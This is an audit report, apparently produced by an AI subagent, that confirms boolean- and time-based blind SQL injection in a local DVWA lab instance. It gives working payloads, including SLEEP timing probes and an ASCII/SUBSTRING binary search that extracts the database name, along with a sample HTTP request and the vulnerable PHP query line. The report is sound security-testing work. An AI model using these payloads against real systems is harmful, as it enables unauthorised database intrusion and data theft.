# H9 Independent Audit — Blind SQL injection (boolean + time-based)

**Hypothesis:** The user-ID lookup at `vulnerabilities/sqli_blind/` returns no query output, but boolean or time-based blind SQL injection is possible.

**Class:** sqli-blind  
**Location:** `vulnerabilities/sqli_blind/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (security=low)  
**Date:** 2026-08-02

## Setup

1. Fresh session: login as `admin` / `password` with DVWA login `user_token`.
2. Set cookie `security=low` via `/security.php`.
3. Endpoint under test: `GET /vulnerabilities/sqli_blind/?id=<payload>&Submit=Submit`.

**Success criteria (defined before probing):**

- **Blind channel only:** responses must not dump row fields (first/last name); only existence feedback.
- **Boolean:** true SQL condition → HTTP 200 + `User ID exists in the database.`; false → HTTP 404 + `User ID is MISSING from the database.`
- **Time-based:** `SLEEP(n)` when condition is true delays response by ~n seconds vs near-instant when false.
- **Impact:** extract at least one secret (e.g. `DATABASE()`) via boolean binary search.

## Observation 1 — No in-band query result dump

Baseline requests:

| Payload | HTTP | Body message |
|---------|------|--------------|
| `id=1` | 200 | `User ID exists in the database.` |
| `id=99999` | 404 | `User ID is MISSING from the database.` |

Neither response includes first name, surname, or other selected columns — only the boolean existence string. Channel is blind by design.

## Observation 2 — Boolean-based blind SQLi (independent payloads)

Injected into `id` (single-quoted context, MySQL):

| Payload | HTTP | exists? | missing? |
|---------|------|---------|----------|
| `1' AND '1'='1` | 200 | yes | no |
| `1' AND '1'='2` | 404 | no | yes |
| `1' AND 1=1-- -` | 200 | yes | no |
| `1' AND 1=2-- -` | 404 | no | yes |
| `1' AND (SELECT COUNT(*) FROM users)>0-- -` | 200 | yes | no |
| `1' AND (SELECT COUNT(*) FROM users)<0-- -` | 404 | no | yes |

True predicates mirror a real existing user; false predicates mirror a non-existent user. Response status and body are fully attacker-controllable via the SQL boolean, without any data column reflection.

Example request:

```http
GET /vulnerabilities/sqli_blind/?id=1%27+AND+1%3D1--+-&Submit=Submit HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

Response body contains `<pre>User ID exists in the database.</pre>` (HTTP 200).

Same with `1=2` → HTTP 404 and `<pre>User ID is MISSING from the database.</pre>`.

## Observation 3 — Time-based blind SQLi

| Payload | ~elapsed | notes |
|---------|----------|-------|
| `1' AND SLEEP(3)-- -` | **3.011 s** | delayed; body still MISSING (SLEEP nullifies AND row set) |
| `1' AND IF(1=2,SLEEP(3),0)-- -` | **0.008 s** | no delay (false branch) |
| `1' AND IF(1=1,SLEEP(3),0)-- -` | **3.016 s** | delayed (true branch) |

Server-side MySQL `SLEEP` is evaluated from injected SQL. Timing alone distinguishes true vs false without relying on the existence string (though that channel remains available).

## Observation 4 — Data exfiltration via boolean binary search

Extracted `DATABASE()` character-by-character:

```
1' AND LENGTH(DATABASE())=4-- -     → exists (true)
1' AND ASCII(SUBSTRING(DATABASE(),1,1))>N-- -   (binary search N)
...
```

Recovered value: **`dvwa`** (positions 1–4: `d`,`v`,`w`,`a`).

This is not theoretical — the boolean oracle exfiltrates real schema metadata through the exists/missing responses alone.

## Source corroboration (read-only clone; not used as sole proof)

`targets/dvwa/vulnerabilities/sqli_blind/source/low.php` builds:

```php
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

then sets `$exists = (mysqli_num_rows($result) > 0)` and emits only exists/MISSING messages — matching live behavior. Live probes above are sufficient on their own; source confirms the sink is unparameterized string concat into SQL.

## Verdict

**audited-confirmed.** At security=low, `vulnerabilities/sqli_blind/` is vulnerable to both boolean-based and time-based blind SQL injection via the `id` GET parameter. No row data is reflected in-band, but attacker-controlled true/false SQL conditions flip HTTP status + exists/MISSING text, and `SLEEP` introduces measurable delays. Boolean binary search successfully extracted `DATABASE()='dvwa'`.

## Success criterion used

Own payloads only: boolean true/false pairs, independent SLEEP timing markers, and auditor-chosen extraction of `DATABASE()` — all observed live against `http://localhost:4280` with security=low. Verifier evidence was not opened.
